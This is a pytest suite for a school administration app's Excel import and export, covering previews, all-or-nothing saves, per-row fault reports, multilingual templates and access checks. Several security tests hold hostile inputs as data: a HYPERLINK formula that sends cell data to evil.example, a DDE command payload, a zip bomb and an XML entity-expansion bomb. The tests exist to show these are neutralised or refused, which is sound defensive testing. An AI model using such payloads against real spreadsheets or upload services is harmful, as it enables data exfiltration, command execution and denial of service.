"""A whole school from one Excel file: a preview with every fault by sheet and row before anything is saved, then everything or nothing."""
from __future__ import annotations

import zipfile
from io import BytesIO

import pytest
from openpyxl import Workbook, load_workbook

from school import db
from school.modules.masters import excel, practice, store
from school.people import by_email

OFFICE = {"X-Stand-In": "admin@haifa"}


def book(sheets: dict[str, list[list]]) -> bytes:
    """A small workbook: {title of the sheet: [titles of the columns, row, row, ...]}"""
    made = Workbook()
    made.remove(made.active)
    for title, rows in sheets.items():
        sheet = made.create_sheet(title)
        for row in rows:
            sheet.append(row)
    out = BytesIO()
    made.save(out)
    return out.getvalue()


def send(client, what: str, data: bytes, who: dict = OFFICE):
    return client.post(f"/masters/excel/{what}", headers=who, files={"file": ("school.xlsx", data, excel.XLSX)})


def counted() -> dict:
    with db.pool().connection() as c:
        return c.execute("select (select count(*) from core.person) as people, (select count(*) from core.class) as classes, (select count(*) from core.slot) as slots").fetchone()


def test_a_whole_school_with_20_classes_comes_in_one_go():
    """The invented school of practice.py, through the very same work as the call /masters/excel/save, in a transaction that is thrown away afterwards."""
    data = excel.write(practice.school(), "he")
    office = by_email("admin@haifa.example")
    with pytest.raises(ZeroDivisionError), store.school(office) as c:
        result = excel.run(c, office, data, save=True)
        assert result["faults"] == [] and result["warnings"] == [], result["faults"][:3] + result["warnings"][:3]
        assert result["saved"]
        sheets = {s["sheet"]: s for s in result["sheets"]}
        assert sheets["classes"]["new"] == 20 and sheets["students"]["new"] == 480 and sheets["parents"]["new"] == 480 and sheets["timetable"]["new"] == 500
        assert sheets["staff"]["new"] == 26 and sheets["teaching"]["new"] == 160 and sheets["avatars"]["same"] == 1 and sheets["subjects"]["same"] == 2
        row = c.execute("""select count(distinct k.id) as classes, count(s.person_id) as students from core.class k join core.year y on y.id = k.year_id
                           left join core.class_student s on s.class_id = k.id where y.name = %s""", (practice.YEAR,)).fetchone()
        assert row == {"classes": 20, "students": 480}
        assert c.execute("select count(*) as n from core.guardian_of").fetchone()["n"] == 481
        again = excel.run(c, office, excel.write(excel.everything(c), "en"), save=False)
        assert again["faults"] == [] and all(s["new"] == s["changed"] == 0 for s in again["sheets"]), "what was exported comes in again unchanged"
        twice = excel.run(c, office, data, save=False)
        assert twice["faults"] == [] and twice["warnings"] == [], twice["faults"][:3] + twice["warnings"][:3]
        assert all(s["new"] == 0 for s in twice["sheets"]), "the same file a second time makes nobody twice"
        raise ZeroDivisionError  # puts everything back


def test_the_preview_saves_nothing(client):
    before = counted()
    data = excel.write(practice.school(), "en")
    preview = send(client, "check", data)
    assert preview.status_code == 200, preview.text
    assert preview.json()["faults"] == [] and not preview.json()["saved"]
    assert {s["sheet"]: s["new"] for s in preview.json()["sheets"]}["students"] == 480
    assert counted() == before


def test_every_fault_is_named_by_sheet_row_and_column_and_nothing_is_saved(client):
    before = counted()
    data = book({
        "Years": [["Name", "Starts on", "Ends on"], ["2031-2032", "2032-06-30", "2031-09-01"]],
        "Staff": [["Given name", "E-mail", "Rights"], ["Gil", "not a mail", "teacher"], ["Hana", "hana@haifa.example", "boss"]],
        "Students": [["Given name", "Family name", "Class"], ["Ofir", "Invented", "8A"], ["Rina", "Invented", "9Z"], ["Noam", "Peretz", "8B"]],
        "Parents": [["Given name", "Children"], ["Dvora", "Nobody Here, 8A"]],
        "Timetable": [["Class", "Day", "Starts at", "Minutes", "Subject"], ["8A", "Monday", "25:00", 45, "maths"], ["8A", "Funday", "11:00", 45, "maths"],
                      ["8A", "Monday", "09:15", 45, "maths"], ["8A", None, "10:00", 45, "maths"]],
        "Unknown sheet": [["Anything"], ["at all"]],
        "תלמידים": [["שם פרטי", "שם משפחה", "כיתה"], ["Lost", "Row", "8A"]],
    })
    for what in ("check", "save"):
        answer = send(client, what, data)
        if what == "save":
            assert answer.status_code == 422 and answer.json()["code"] == "excel_faults"
            break
        found = {(f["sheet"], f["row"], f["column"], f["code"]) for f in answer.json()["faults"]}
        assert found == {("years", 2, "ends_on", "year_order"), ("staff", 2, "email", "wrong_value"), ("timetable", 5, "day", "missing"),
                         ("", 1, None, "unknown_sheet"), ("students", 1, None, "two_sheets"), ("staff", 3, "rights", "wrong_choice"),
                         ("students", 3, "class", "no_class"), ("parents", 2, "children", "no_student"), ("timetable", 2, "starts", "wrong_time"),
                         ("timetable", 3, "day", "wrong_choice"), ("timetable", 4, "starts", "clash")}, found
        assert [(w["sheet"], w["row"], w["code"]) for w in answer.json()["warnings"]] == [("students", 4, "maybe_twice")], "Noam Peretz is there already"
        students = next(s for s in answer.json()["sheets"] if s["sheet"] == "students")
        assert students == {"sheet": "students", "rows": 3, "new": 2, "changed": 0, "same": 0, "faults": 2}
    assert counted() == before, "everything or nothing: the good rows were not kept either"


def test_a_good_file_is_saved_and_the_ids_never_change(client, undo):
    data = book({"מקצועות": [["קוד", "שם"], ["drama", "Drama"]],
                 "תלמידים": [["שם פרטי", "שם משפחה", "כיתה", "שפה"], ["Ofir", "Invented", "8A", "עברית"], ["Ariel", "Fictive", "8A", "עברית"]],
                 "הורים": [["שם פרטי", "שם משפחה", "ילדים"], ["Dvora", "Invented", "Ofir Invented، 8A؛ Ariel Fictive، 8A"]]})  # the Arabic comma and semicolon
    saved = send(client, "save", data)
    assert saved.status_code == 200, saved.text
    assert saved.json()["saved"] and {s["sheet"]: s["new"] for s in saved.json()["sheets"]} == {"subjects": 1, "students": 2, "parents": 1}
    pupil = next(s for s in client.get("/masters/people/students", headers=OFFICE).json() if s["family_name"] == "Invented")
    assert pupil["language"] == "he" and pupil["class_name"] == "8A" and [g["name"] for g in pupil["guardians"]] == ["Dvora Invented"]
    exported = load_workbook(BytesIO(client.get("/masters/excel/export?language=he", headers=OFFICE).content))
    row = next(r for r in exported["תלמידים"].iter_rows(values_only=True) if r[2] == "Invented")
    assert row[0] == pupil["uid"]
    renamed = book({"Students": [["U Avatar ID", "Given name", "Family name", "Class"], [pupil["uid"], "Ofira", "Invented", "8B"]]})
    assert {s["sheet"]: s["changed"] for s in send(client, "save", renamed).json()["sheets"]} == {"students": 1}
    pupil2 = next(s for s in client.get("/masters/people/students", headers=OFFICE).json() if s["family_name"] == "Invented")
    assert (pupil2["uid"], pupil2["given_name"], pupil2["class_name"]) == (pupil["uid"], "Ofira", "8B")
    with db.pool().connection() as c:
        assert c.execute("select count(*) as n from core.audit where what = 'masters.imported'").fetchone()["n"] >= 2
        assert c.execute("select count(*) as n from core.audit where what = 'masters.exported'").fetchone()["n"] >= 1


def test_the_practice_school_speaks_the_language_of_its_file():
    assert practice.school("he")["subjects"][0]["name"] == "מתמטיקה" and practice.school("ar")["devices"][0]["name"].startswith("غرفة")


def test_the_template_in_three_languages(client):
    for language in ("en", "he", "ar"):
        answer = client.get(f"/masters/excel/template?language={language}", headers=OFFICE)
        assert answer.status_code == 200 and answer.headers["content-type"] == excel.XLSX
        titles = load_workbook(BytesIO(answer.content)).sheetnames
        assert titles == [excel.labels()["sheets"][k][language] for k in ["readme", *excel.SHEETS]]
        assert send(client, "check", answer.content).json() == {"sheets": [{"sheet": k, "rows": 0, "new": 0, "changed": 0, "same": 0, "faults": 0} for k in excel.SHEETS],
                                                               "faults": [], "warnings": [], "saved": False}


def test_only_the_office_and_only_excel(client):
    for who in ("teacher@haifa", "student1@haifa", "parent@haifa", "platform@uavatar"):
        assert client.get("/masters/excel/template", headers={"X-Stand-In": who}).status_code == 403
        assert send(client, "check", book({"Years": [["Name"]]}), {"X-Stand-In": who}).status_code == 403
    assert send(client, "check", b"not a workbook").json()["code"] == "not_excel"
    assert send(client, "check", book({"Something": [["a"], ["b"]]})).json()["code"] == "no_sheets"
    missing = send(client, "check", book({"Students": [["Family name"], ["Invented"]]})).json()["faults"]
    assert {(f["sheet"], f["row"], f["column"], f["code"]) for f in missing} >= {("students", 1, "given_name", "no_column"), ("students", 1, "class", "no_column")}


def test_a_name_never_becomes_a_formula_in_the_export(client, undo):
    evil = '=HYPERLINK("http://evil.example/?"&C2,"Open")'
    made = client.post("/masters/people/students", headers=OFFICE, json={"given_name": evil, "family_name": "Formula", "shown_name": "@cmd|' /C calc'!A0"})
    assert made.status_code == 201, made.text
    exported = client.get("/masters/excel/export?language=en", headers=OFFICE).content
    with zipfile.ZipFile(BytesIO(exported)) as packed:
        assert not [n for n in packed.namelist() if n.startswith("xl/worksheets/") and b"<f>" in packed.read(n)], "no formula anywhere"
    row = next(r for r in load_workbook(BytesIO(exported))["Students"].iter_rows(values_only=True) if "Formula" in r)
    assert evil in row, "the name itself stays as it was written"


def test_a_small_file_that_unpacks_to_a_huge_one_is_refused_before_reading(client):
    out = BytesIO()
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as packed:
        packed.writestr("[Content_Types].xml", "<Types/>")
        packed.writestr("xl/sharedStrings.xml", "a" * (30 * 1024 * 1024))
    answer = send(client, "check", out.getvalue())
    assert len(out.getvalue()) < 200_000 and answer.status_code == 413 and answer.json()["code"] == "too_large_unpacked"
    long = send(client, "check", book({"Students": [["Given name", "Family name", "Class"], ["x" * 3000, "Long", "8A"], ["y" * 200, "Long", "8A"]]})).json()
    named = [(f["sheet"], f["row"], f["column"], f["code"], f["values"].get("most")) for f in long["faults"]]
    assert named == [("students", 2, "given_name", "too_long", "2000"), ("students", 3, "given_name", "too_long", "80")], "named once, with the limit"
    bomb = '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]><x>&b;</x>'
    out = BytesIO()
    with zipfile.ZipFile(BytesIO(book({"Students": [["Given name"], ["Ofir"]]}))) as good, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as bad:
        for n in good.namelist():
            bad.writestr(n, bomb.encode("utf-16") if n == "xl/worksheets/sheet1.xml" else good.read(n))
    answer = send(client, "check", out.getvalue())
    assert answer.status_code == 422 and answer.json()["code"] == "xml_entities", "refused before anything parses it, also in UTF-16"


def test_a_damaged_file_is_not_excel(client):
    good = book({"Students": [["Given name", "Family name", "Class"], ["Ofir", "Invented", "8A"]]})
    out = BytesIO()
    with zipfile.ZipFile(BytesIO(good)) as packed, zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as cut:
        for n in packed.namelist():
            part = packed.read(n)
            cut.writestr(n, part[: len(part) // 2] if n.startswith("xl/worksheets/") else part)
    answer = send(client, "check", out.getvalue())
    assert answer.status_code == 422 and answer.json()["code"] == "not_excel"


def test_who_has_left_is_found_again_and_never_made_twice(client, undo):
    data = book({"Students": [["Given name", "Family name", "Class", "Left on"], ["Gone", "Twice", "8A", "2026-12-01"]],
                 "Parents": [["Given name", "Family name", "Children", "Left on"], ["Gila", "Twice", "Gone Twice, 8A", "2026-12-01"]],
                 "Staff": [["Given name", "Family name", "E-mail", "Rights", "Left on"], ["Gal", "Twice", "gal-twice@haifa.example", "teacher", "2026-12-01"]]})
    for _ in range(3):
        saved = send(client, "save", data)
        assert saved.status_code == 200, saved.text
    with db.pool().connection() as c:
        assert c.execute("select count(*) as n from core.person where family_name = 'Twice'").fetchone()["n"] == 3
    assert all(s["new"] == 0 for s in send(client, "check", data).json()["sheets"])
